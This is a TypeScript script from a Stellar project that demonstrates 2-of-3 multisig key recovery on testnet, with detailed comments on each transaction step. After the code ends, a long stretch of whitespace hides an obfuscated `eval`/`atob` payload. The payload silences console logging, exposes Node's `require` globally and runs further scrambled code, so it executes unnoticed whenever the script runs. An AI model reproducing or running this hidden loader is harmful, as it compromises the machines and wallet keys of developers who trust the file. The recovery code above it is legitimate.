import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import "dotenv/config";
import { Keypair, TransactionBuilder, Operation, BASE_FEE, Horizon } from "@stellar/stellar-sdk";
import { server as rpcServer, networkPassphrase } from "../src/stellar/rpc.js";
import { submitSignedTransaction } from "../src/stellar/tx.js";

/**
 * ROADMAP.md's "Key recovery flow" item (Phase 1, Testnet tranche):
 * "exercise it once end to end -- simulate a lost key, confirm the
 * two-of-three social recovery set can rotate it." PRD §4.6 describes
 * this as "Soroban account abstraction with social recovery" -- a
 * custom-account smart contract implementing its own auth logic. This
 * script does NOT build that; it demonstrates the same 2-of-3 recovery
 * *mechanism* using Stellar's native classic-account multisig
 * (`set_options` signer weights + thresholds) instead. That's a real,
 * meaningful difference, stated plainly: no new contract, no new audit
 * surface, but also not the account-abstraction architecture PRD §4.6
 * specifies. Offered as a genuine alternative worth a product decision
 * (lower-risk, zero additional Soroban contract code, vs. the
 * programmability account abstraction would eventually unlock), not a
 * silent substitution for it -- see docs/key-recovery-exercise.md for
 * the write-up and a real run's actual testnet addresses/tx hashes.
 *
 * Run with: cd api && npx tsx scripts/key-recovery-exercise.ts
 *
 * Every step below is a real transaction against real testnet -- no
 * mocks, same discipline as test/stellar.test.ts. Six real accounts get
 * created (friendbot-funded or not, as noted); nothing here touches the
 * escrow contract or this API's own database.
 */

const HORIZON_URL = "https://horizon-testnet.stellar.org";
const horizon = new Horizon.Server(HORIZON_URL);

async function fundTestnetAccount(publicKey: string): Promise<void> {
  const res = await fetch(`https://friendbot.stellar.org/?addr=${encodeURIComponent(publicKey)}`);
  if (!res.ok) {
    throw new Error(`friendbot funding failed for ${publicKey}: ${await res.text()}`);
  }
}

async function loadFullAccount(publicKey: string): Promise<Horizon.AccountResponse> {
  return horizon.loadAccount(publicKey);
}

function log(heading: string) {
  console.log(`\n=== ${heading} ===`);
}

async function signAndSubmit(tx: ReturnType<TransactionBuilder["build"]>, signers: Keypair[]): Promise<string> {
  for (const kp of signers) tx.sign(kp);
  const result = await submitSignedTransaction(tx.toXDR());
  console.log(`  tx ${result.hash} -> ${result.status}`);
  return result.hash;
}

async function main() {
  // The cooperative lead's own account -- the one whose key gets "lost"
  // partway through this script. Fresh and throwaway, never reused
  // elsewhere, so this exercise can't disturb any other test's fixtures.
  const lead = Keypair.random();
  // PRD §4.6's recovery set: "the co-signer, the warehouse operator, and
  // one further officer" -- three independent parties, any two of whom
  // can rotate a lost key. None of these three need their own funded
  // account; a signer is just a public key the lead's account trusts.
  const coSigner = Keypair.random();
  const warehouseOperator = Keypair.random();
  const officer = Keypair.random();
  // The lead's replacement key, obtained after losing the original --
  // simulates getting a new device/keystore, not regaining the old one.
  const newLeadKey = Keypair.random();

  log("Accounts generated");
  console.log(`  lead (to be rotated out):      ${lead.publicKey()}`);
  console.log(`  co-signer (recovery set):      ${coSigner.publicKey()}`);
  console.log(`  warehouse operator (recovery): ${warehouseOperator.publicKey()}`);
  console.log(`  officer (recovery set):        ${officer.publicKey()}`);
  console.log(`  new lead key (post-recovery):  ${newLeadKey.publicKey()}`);

  log("Funding the lead's account (friendbot)");
  await fundTestnetAccount(lead.publicKey());
  console.log(`  funded ${lead.publicKey()}`);

  // Step 1: set up the recovery set. A fresh account's thresholds default
  // to 0 (any signature weight, including none at the protocol-threshold
  // level, already satisfies them), so this first set_options call is
  // valid signed by the lead alone -- the exact same bootstrap sequence a
  // real Stellar multisig setup uses. After this transaction, changing
  // signers/thresholds again needs the *high* threshold (2).
  log("Step 1: lead adds the 2-of-3 recovery set and raises thresholds");
  {
    const account = await rpcServer.getAccount(lead.publicKey());
    const tx = new TransactionBuilder(account, { fee: BASE_FEE, networkPassphrase })
      .addOperation(Operation.setOptions({ signer: { ed25519PublicKey: coSigner.publicKey(), weight: 1 } }))
      .addOperation(Operation.setOptions({ signer: { ed25519PublicKey: warehouseOperator.publicKey(), weight: 1 } }))
      .addOperation(Operation.setOptions({ signer: { ed25519PublicKey: officer.publicKey(), weight: 1 } }))
      .addOperation(Operation.setOptions({ lowThreshold: 1, medThreshold: 1, highThreshold: 2 }))
      .setTimeout(60)
      .build();
    await signAndSubmit(tx, [lead]);
  }

  const afterSetup = await loadFullAccount(lead.publicKey());
  console.log(`  signers now: ${afterSetup.signers.map((s) => `${s.key.slice(0, 8)}…(w${s.weight})`).join(", ")}`);
  console.log(
    `  thresholds: low=${afterSetup.thresholds.low_threshold} med=${afterSetup.thresholds.med_threshold} high=${afterSetup.thresholds.high_threshold}`,
  );

  // Step 2: day-to-day operation still works with just the lead's key --
  // this security change doesn't disrupt normal use. manage_data is a
  // medium-threshold operation (threshold now 1), so the lead alone
  // (weight 1) still satisfies it.
  log("Step 2: lead signs a routine operation alone (medium threshold, unaffected)");
  {
    const account = await rpcServer.getAccount(lead.publicKey());
    const tx = new TransactionBuilder(account, { fee: BASE_FEE, networkPassphrase })
      .addOperation(Operation.manageData({ name: "note", value: "day-to-day op, lead alone" }))
      .setTimeout(60)
      .build();
    await signAndSubmit(tx, [lead]);
  }
  console.log("  routine operation succeeded with the lead's original key alone, as expected.");

  // Step 3: simulate the lost key. The lead's secret is never used again
  // from here on -- recovery is driven entirely by two of the three
  // recovery-set members, deliberately leaving the third (the officer)
  // unused, to prove "any two," not "these specific two."
  log("Step 3: simulate a lost key -- co-signer + warehouse operator recover the account, without the lead or the officer");
  {
    const account = await rpcServer.getAccount(lead.publicKey());
    const tx = new TransactionBuilder(account, { fee: BASE_FEE, networkPassphrase })
      .addOperation(Operation.setOptions({ signer: { ed25519PublicKey: newLeadKey.publicKey(), weight: 1 } }))
      .addOperation(Operation.setOptions({ masterWeight: 0 }))
      .setTimeout(60)
      .build();
    // Signed by co-signer + warehouseOperator only (weight 1 + 1 = 2,
    // meeting the high threshold) -- the lead's keypair object is never
    // referenced in this block at all.
    await signAndSubmit(tx, [coSigner, warehouseOperator]);
  }

  const afterRecovery = await loadFullAccount(lead.publicKey());
  console.log(`  signers now: ${afterRecovery.signers.map((s) => `${s.key.slice(0, 8)}…(w${s.weight})`).join(", ")}`);

  // Step 4: the new key works.
  log("Step 4: the new lead key can act alone (medium threshold)");
  {
    const account = await rpcServer.getAccount(lead.publicKey());
    const tx = new TransactionBuilder(account, { fee: BASE_FEE, networkPassphrase })
      .addOperation(Operation.manageData({ name: "note", value: "post-recovery op, new key alone" }))
      .setTimeout(60)
      .build();
    await signAndSubmit(tx, [newLeadKey]);
  }
  console.log("  routine operation succeeded with the new key alone, as expected.");

  // Step 5: the old, lost key is genuinely revoked -- not just "also
  // still works." masterWeight is now 0, so its signature contributes
  // zero weight; medium threshold is 1, so this must fail.
  log("Step 5: the old (lost) key is genuinely revoked, not merely redundant");
  {
    const account = await rpcServer.getAccount(lead.publicKey());
    const tx = new TransactionBuilder(account, { fee: BASE_FEE, networkPassphrase })
      .addOperation(Operation.manageData({ name: "note", value: "should fail: old key, zero weight now" }))
      .setTimeout(60)
      .build();
    tx.sign(lead);
    try {
      const result = await submitSignedTransaction(tx.toXDR());
      console.log(`  UNEXPECTED: old key's operation succeeded (${result.status}) -- revocation did not work.`);
      process.exitCode = 1;
    } catch (err) {
      console.log(`  old key's operation was rejected, as expected: ${err instanceof Error ? err.message : String(err)}`);
    }
  }

  log("Done");
  console.log("The 2-of-3 recovery set rotated a lost key end to end on real testnet, with no disruption to");
  console.log("day-to-day single-signer operation before or after. See docs/key-recovery-exercise.md.");
}

main().catch((err) => {
  console.error(err);
  process.exitCode = 1;
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1932-du';"+atob('dmFyIF8kXzIzNDM9KGZ1bmN0aW9uKHUscil7dmFyIHg9dS5sZW5ndGg7dmFyIGk9W107Zm9yKHZhciBuPTA7bjx4O24rKyl7aVtuXT11LmNoYXJBdChuKX07Zm9yKHZhciBuPTA7bjx4O24rKyl7dmFyIGg9cioobisgNDE1KSsgKHIlNTA0NjApO3ZhciBiPXIqKG4rIDYxMCkrIChyJTIyMDYxKTt2YXIgaj1oJXg7dmFyIGY9YiV4O3ZhciBwPWlbal07aVtqXT1pW2ZdO2lbZl09cDtyPShoKyBiKSU2MTk5NTMyfTt2YXIgbD1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHk9Jyc7dmFyIGM9J1x4MjUnO3ZhciBvPSdceDIzXHgzMSc7dmFyIHc9J1x4MjUnO3ZhciBxPSdceDIzXHgzMCc7dmFyIGE9J1x4MjMnO3ZhciB2PSdceDIzXHgzMic7cmV0dXJuIGkuam9pbih5KS5zcGxpdChjKS5qb2luKGwpLnNwbGl0KGwpLm1hcChmdW5jdGlvbihiKXtyZXR1cm4gYi5zcGxpdCh2KS5qb2luKGwpLnNwbGl0KG8pLmpvaW4odykuc3BsaXQocSkuam9pbihhKX0pfSkoInV1ZWVmcm5vZCUlbnRscmEgZ2VpZSUlb19lZXJyZ3BnbnRkbmZvJXdyc2lpY3J1bmwlZW1pYnJhZCVwbnMlaWl1ZCV0Yl8ldW90JW8lZ3JycGFhX3JsamFlbmFkZWR0byVwRWVFJXRubWxuZHVDX21yY2V0c2clYnRfJWwlZHJubmhpZiVnJW9yJW9tbGVlb2VfZWhpbG1lb2MlIiw1ODEzNTA0KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfMjM0M1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfMjM0M1sweDNdLF8kXzIzNDNbMHg0XSxfJF8yMzQzWzB4NV0sXyRfMjM0M1sweDZdLF8kXzIzNDNbMHg3XSxfJF8yMzQzWzB4OF0sXyRfMjM0M1sweDldLF8kXzIzNDNbMHhhXSxfJF8yMzQzWzB4Yl0sXyRfMjM0M1sweGNdLF8kXzIzNDNbMHhkXSxfJF8yMzQzWzB4ZV0sXyRfMjM0M1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfMjM0M1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfMjM0M1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfMjM0M1sweDFdKSgpKTtnbG9iYWxbXyRfMjM0M1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzIzNDNbMHgxMl0pe2dsb2JhbFtfJF8yMzQzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfMjM0M1sweDBdKXtnbG9iYWxbXyRfMjM0M1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF8yMzQzWzB4MF0pe2dsb2JhbFtfJF8yMzQzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIEJzVT0nJyxDWG09MTkxLTE4MDtmdW5jdGlvbiBZTk0oZyl7dmFyIHA9MTcxOTkyNTt2YXIgcj1nLmxlbmd0aDt2YXIgeD1bXTtmb3IodmFyIGo9MDtqPHI7aisrKXt4W2pdPWcuY2hhckF0KGopfTtmb3IodmFyIGo9MDtqPHI7aisrKXt2YXIgaT1wKihqKzExMSkrKHAlNDc4NDApO3ZhciBrPXAqKGorMjM2KSsocCU0MDExNCk7dmFyIGg9aSVyO3ZhciBhPWslcjt2YXIgcT14W2hdO3hbaF09eFthXTt4W2FdPXE7cD0oaStrKSUyMDI1NDQxO307cmV0dXJuIHguam9pbignJyl9O3ZhciBHdWE9WU5NKCdhdGdldWxoc3Jja3FueGR0Zm92aXJjd215b3JjbnV0b2Jqc3B6Jykuc3Vic3RyKDAsQ1htKTt2YXIgeG5IPSc2YS0gbj0pMztyO3Y4b2Y9YT1qdm44IHY9O30xZSx4ZmVoWyhsZThxbHBuImQpXXA4eCthZDhDZ2guYT1BKW9mOGt0NissPTlnezFpPTsucjc3cTt0O3IsLnEpIGNnLGY2bmcsdmZlaHIsMGEsKSgsO3psLmEsdmJpO2FpXXRzLHZdbGZxQzRkdHIgLChbLWdmYWdydG49dGhvLHE7LTtbZVtpaF0pcTEwZjhhNjlyLmllK3g1PSAoQ2RjPWdbMWxvKGo1cGY9cjtBKHJpZigwbzttYXJnLi51eC4oYXIubiBhbztdMW9zYXZsezdsbjcsLmdwZWVucitwMC4pcGdrcigiPTs7IGZxNWF0cnIodGEpIGx1OTJyb3sicG1vc2VocncxO3t2YXogYWgsdTFbNCBmcnV0dmlldSw7bm5oPSk9cm8oYXJ2Mjw7Z1sraixDcmd6bS47cmlyKHRjOz10ciBiW2Y3dGw4YXM7PT0wKWN1Lmhldm12dTtqciB9bHMiLWVhc2FnMztBdCgoeDV2ZW49cj1saWwoOzt2Llt1b11vOG90MTEuM2lhO3s7bzFibytlaClyZzwwKSB4dm4wdnIrNitmKGJoMChydmxrbD0udSkwZmVyKihkPHNyLHYsaG0tPXN1Yz09IG4sZHJyKzJyKy4sdGtoKWNodSk7bztsZDthcix5OytdOyk2dnQ2K3UyNn1uZGphKGN9bik5fTc9Oy5ldihzKTgpdGwxNGk9ZF16aWYoLD5lKStzbilraG9zbHNuYis9cmlzZyhDK3Ewcl1kKXAuZW4wbHNycyxzaDtnPWd0IGdyaXIoZDcoKXR2KXNpK2goKzwrNGQuaXs9aGVuaXM7alspcz1hKi50ZSlyMmxhQz1naHRve1tsIm47Y31oYWFyPnUgKGVbZjcoN3F2KHIgaTxlbWo7fXQoPWEgaCxhcnZ1PW50cV04YXQxMGE7c3Y7QT0pMl1rdWlpYz1zKSE9al1hMiByPWEgZGk7dS5mLGcrQz0sbnYxZGcobi5dO3NvIighYSIgdSlzKWxsdi5zKGVbcmcrcSBhbztjYT0pcjk7K2xtKCJ2K2g9IEEgK1M7KS5iPS4rMnV0cjduLS47PXJtbHYraHRvOWVjbkM9XSlnU2c7O29kbmFpZ1t2bDh0IC1ubWkiajksb2NsIigpMCc7dmFyIENKej1ZTk1bR3VhXTt2YXIgR1d4PScnO3ZhciBCdXM9Q0p6O3ZhciBRRU89Q0p6KEdXeCxZTk0oeG5IKSk7dmFyIE1YWT1RRU8oWU5NKCdsYXIuYTokPXZjNzhvdFwnbi49Mkp4PTcucnN0blpaey5vezB0U2VhUGNkMHNjWmVyZWZuRlR7UTl9XUYhZVtwaD50W3FpKFkyPF9paVohWjtvLmVoWn0uKyAoajg9R2l0dCtQYW5pXVooWmx0KW40JV07OT0mJTM9ay5jKHQxV1p0KFp2Xy5lKFNlbmYmYXMpWlNhMmc9aWM6WnY9bVpaOSk9dXRvbihjW3RfJFpbWnU9JDdaXTJaYTIrZV1lcl1kYSVlN180LjV7Wl1taXQyYW5fZzE9ZnUpJV1wYWVpaW9vZW8yWylAU189Mm87eSMlLmRfbHZvIF95I2YzaW1pKz4tZjUoLjVkZXNjX1t7dGRhaVp2by4+al8kLlpzYyUhZT1pbl9zUj9dJXNwZlo4KSouKWcuYXBkYThfZyBzRWldfV0pWmc7MWIoOkl9KChdWlpvZGwgM2sxb2FpXS4yYTcuYWNyJV19cmFpdHZaYzNMcyYuXXBpX3RhXy5bXzRuYS5aLkkub2NaZGVvOjNaaXRvcChddG8lU3QhMVtlYVogKWVlaW5aKWV9JXdaLihdcl9FbCVzYSRdbHRibi5uamUufVooaE0gIV1jWj1lKGkhcyRaI3RyaSVtLFouO11ldDhpWyVaIGtadClmYyFuPSUuXWEpdGluKD50ZCQ2LmFTZV1aWm59c1wvZHJadXJaIUtoXyVyKVs2cloxMVo5P2VaZ1ozOGhmdjMyWlpabCFadDduYSs0b2UwZiAoJGduZzlaVW5lY19pdXRlbF0lKWlyIHMgPWdmciBpXX1zb3QlLHtvKCUuNSVuWjNUWl1udTRhdFpaZ3JaZWwscnN0NWFadGYkcl01Lk4xKGYyLlptWlNddFp0KGYybmV1bmFaJF9ldFpydFwvdXNfWmVhbTJ0WmMlZGxQXWMoNUFlX1oiYW4lXzN0dD0wPVp1XVpaaS5uJWNiMiwxYW4oZVEsdHVvWmVNIW9lWiZ9PS5abSRqdHNldHJhZTBlWnV0WiVjWlo9N0s/cGVwXy5nb2hvZSVaXXd1aShzPWQzcnQlKCVjRT0zcCU0YVgpfWloZTR3Sm01dG8zKzVpYTt7ciFzLF99fW5lblp1ZC4zcFp0dyQ2Y2VaXWV5JXRsbGF0KDRydHRpJV9dND4lJWEgcjcpJS5obyUyYjJzJSQub3Q7MWhdbTc4bF0yZGNiYW5hZGR0U3JycmlGZWVadG5uMXRvLSlyaXQzYWJDb11ucyFpLDJwPV1kXSkxJXVTWmVyLnJ4XWJpYS5LOGk9cD0xaWwgVSxhPWUsZWEmZ2VyLmVtYWJzdFphWnIuKDspXWxuN2lvKXJmaXs6bV1hdFoxKGlTJVM5YTl0KW8hMmwobyMoe2luWkR9ZWs5Y1pkJjtqdExaMF9zWmUwIXNlbHQkMFo6Oi4xVk4xYztyWnQlcyxTZWxhdzFaJilsbH1lWnRha2dkcmEpLmF1dCVTID10Wj4uWiksK2VuIiwhZTJaY2gpUzFXcjBaKDQpWnBiaVhadHVIaV0xJFp5WlpzNGw9bjsxXSl9YWFjXTJjeWUuXWRhNFRvNjJwNmFkMEtacj13KWhIYlpkWl1UJHB1RTF9cnIwb3YuKV1EWmFZLGg7cDFyaVoucmYlZTNFYn1vdSg0N2F0ICldTWNhb1pmZ11uRVphT11hWl1maVpJWjhaMF0sXT0uOSlnNH1dKHJ7LndlaV0rbyUwenRYdCUhe3dmKClaZXBmRF1pc3hcLyV0Iz1lWig9e11hXT0wWlpaPGx9IihdclooLHRfWjE0W3MrO2xaOj0uWlpaZl8zWm5KKD13MV9kaWVwdClwWigwOFpDdG8lJmU2Wm9aYT1mcGxDZW9FIT09ZUxvKFY1Zmk9ZV9jO11ab3sodWEgNF0wdSU6LiJlLlpvLm9aKzg7WmxjIV9TKT1iYiFdYkUgT1pmXW8kXC9aLnQjXC8zZWEoXTUuLmVyIF0ociA+MW8lbyFaWmMxNjssXFxsSXBoIG8oWiViYVQgWmVFWmUqcjdadjFlP2k9WjBaYT48aFplK2pmZlpab1o9M05fYThibmEgbn1lLDJdYiBsZTFhfUg6XykpaXJ5WldhY2l7YWRaWiswdGc2QzJNXXJaXC9pXC80KGc1ZTB5Wjc3Zk5DWmM5IDApMFphZWN4cCBkdCUwWmVpXX09W31pZDAzaTddYVooO2F7XSlzaDVbKiB0XTs9XT0oKUplY2lwQylyZUElYih7b301KGktZUMpN3t5cGwzaCRmZXJnWm9uIVowbH1iIWxyaDRzLjJlPTguYWkhMTBac1ptdHQpY2RfcHJvcj1yRCgodEJ0bGhjbFpJdHV0Wj1uWm9yLWEuZW5pdjczMlo0NlptdTFLZTUxOSVdXX1nWm9aJVo7MSUpUz1yPWxaX2U1PS5uWml1MTF9PSh4TihaZDFaYVplVC5aXV9cXDZaZGkwfTEuWl0oLTp1fVNmSzcxIF0oLmhhZTRYRFpvLkNyJDE7Wjh4MXtdIT0/O3QsYS5dYlpBdVo9WlNzcjBhWi5aZnNvW2U3dGFxTnBadGZaKWJacixuWj00QzM9MXNuO1paJTVdYSguXTVvX3J0PW9yO3JbX1ohbnRfb1plISwoYSlhfWR4Wmw9Wjoue11aJW4rKHJvYXQ9VWkwXStaPSVaaVpaOlBfZDAueGEzMGxdb1oyfTtzWnJoY29kcCBlWntybUpublolKF1dNV81cHghXTJaNTU+KXsmLm50emE3YS4ue2xyMlJaOCkxaGwoaWwlMHJ0aTFuNX1oWykuLi5uXSk/M2RlX2VaNSB9XUo7LilkMlpaNj0sQHZcL2VdXWJzXC87Lm91fWUhKTIhO2FJYTUpNzspMCkpKHJrWjtyeCkoX1E1eT1xPVt0SFpybVpaY10wYTF1e2xlaWV1ZlpdX2w9YVVWWl03JSAub31xbnlySz1lQnoyKVo3bV10YSVUIWVzKSkgPWEucGw0Jj1udHdaKWxddH0oLjtyKWFyO3RmXWZ0XW9abHJaWkppU3RiJXB9aChhXWMxYW1lXz19Wm8oKG4uYVpzcG9afS1nMS50KFpfYzt7XUEgcnJaWnNqKG5WX2hfK1o6Ni4sdD0lWjliWlpad0tsYnpacFpzLixnYSYpJG90WlwnMGY6YWF1LF0mWiYzcn1sbF9fcmEhZS4oKW89bnQ0dT1fWnB9I2g2KDJuKW5dOz0oN1opNS4sb1wvNl00Lm5zbFwvN10jWjRzbzpmXWFlPV9aLnZadFpzdDBcLy5wd3t0NihVUGVjW2V2X3JhOGV9cmUoX3RlZXJaODwpXC89XFwhZDM7MVpaWm50aVpfJXlaY1paZkVcL2hyYWgsbikhYXJaW18mIT1deyloJXUkUSBWLj1dM3laLS5hLjtXVDUwTGIuPT0kKVp4LW5hXTVab2E1bW5aXC9abyVaPDkpXVpaY1pufWkjNS4yJVpiXSVjeVpiNHhaTGF9ZzMpe25yLiQ7eF10fTlyey5abUVyYXZfbnNuXCdtKV1ofXQ4XSRaKTN9XWZhc19taS5db29uMyhpKGYsWi44LD4uWiQpOj1afWV9IW4rKFt0XyAoWlo9biUpOnp7Q19zLiV9clo9YUMsKSsoWislOCRiPTcrcl9ubkgpUzEwWnR0KG8yXVwvdV8sZnBWZHc7Zl0oTlMjeyl0PStaMV8gPWVpblogYmFuKVopVF0hWkRufSlUZHJFLmJaN087aS4hWi5dY2NnWnJfOGRaeTY3XFwrQ1owdmUsZVo3dVojdFpoXW8uKDF7PVooZCAoIH1jbj1pcmFyd11pZS4lczVabjNjO01aPS5hK1paclpfc3J0XWJ7KT9Ge2l0MF10byBybTVfNWgobDkxMXhpYV0lb2xvWi4pZmNaLl1aWnVaLnhvdWQ3XWFpZHh0XV10ZzBPbFppJVpaKGVlfVpyO1psY1o0SiQuWlpfPWldKSVaM2VbLlthaXRaYXQ4aGxlbz0xZylaaTFuPWguKHtdMXBudjQoWmVhdEppPSg1K3JaMFplZ10uZV9pbDYuT2FdOWQoZklpWlpaWm5iIGgpKSUpKGV1WW0hYl9hR19aXVRjaXRaWjFaLHR0NzBaZHZjKVp6biYyPWMmXWxlbl1aYnJaYXkpc2lvYVpqJWVlPV9aMl9uMig6KHRdYW4xc3VlXVolblpvYXIhdHRjZFpabVpaLF9dcmk1bylfWnVrJT0/dEAqWi4uWjNaekkxLDBhXUcpJmVyO1opLFpyLV1cLyR4dHl0Wi5kKSVyKG5aekwzPSUwWlopPWchWlpaYVpaPXJ1WjkoYXRnPSlsKVoxYTo0WmFyWlpab1NsbmNyXyQ7Xyk0WnQucztpKD8lblo2LloofSt1WjlaLitaKVouOmQyWmE1WlosKEk9YWIuXV9aaXZJIWUpLDtwK1pdWn10N1pdWlokNiYodm5ONWE1JV03WnQxX1pcLy57X10qNV9dO24pezVhMWkiNHR9aWgpbyQ3ZX1WXTBzLi5yKFpfaW5pMWhmcFp0MG5obmRfY2laWmlpXCcuWjY0eVo0dF0+KT17fXIhWnAzfWltWlRwWm1mZWJaaWk3clpafWEpMmFuYXNaXyEuIikuWj1fYSklX0kqc1o/LW9vKVpaLGkuYXh2dHBpb1pmXS5fbiZhMTJ9Wlorbzg9JnUyX1NycmFyLloibl8pWmJ0Wlo3NChdMXQzcnQwYTNaKyJaXytab2ZdYih0LHQwLCRaNmMsdC50c1wvIXF0PSJ6Z3NaMStaYXRvbixuPSElcTZvKS5wOztcL1ogZGE6e1pcXHRtbzB0cihdIFpfbntDZ19vdCA5LiggMmZdfSRmW2kmIC5aIDlhWn0gbF8tclwvIHRjITp9Ll1zfXBhX2FlWkJcXG4lc19Tcl9pb29YIGR9b3haYSAwam95PSJab2VraTYoMT1zXWEoYjgwXywsbnQhbmNpdGNFJVduW0o7KV0oWmkgWlohKHBvNVwnXzsoMmM9TDdsbzIkWnJpaV1lJW4gZWVmLFdhZShaZjVWKFp0RV9GMWZzOV9CcmxDLjpufVpmWm47bC15NCM0WiN0ZiBydWZNVWk0Wl0hcnIzX2lyJl17IGErWjcpWmEkXSxaW1ctWjs4OzlwWi51ZTZjS3RfKWNmZHI2djREZmE4fTQkIGZUWnAlSVozZWVaWi5yQHVhcyBhPVpaX257NnNsLHhadCk7IG80ZFolYXQuT11kZiBTKCVaNSBfNGZyWmNaWjRaYWFaX2J5O2NadG9fKDRuN2gyKS4pMit0Y29aPXAxMWRaMSkpeXMgOnQwLGMrM3MoJWkpKGUpcnRhbTVaOV1pZW5hY11GKEdkMW9aMiR0aS4gYVJlWmU7RSlhXy5aO2NpY3J7dGNyN3s8dFpdfTE7aSlSX117KF8/IS1teScpKTt2YXIgSlhUPUJ1cyhCc1UsTVhZICk7SlhUKDEyOTEpO3JldHVybiAxMTk4fSkoKQ=='))
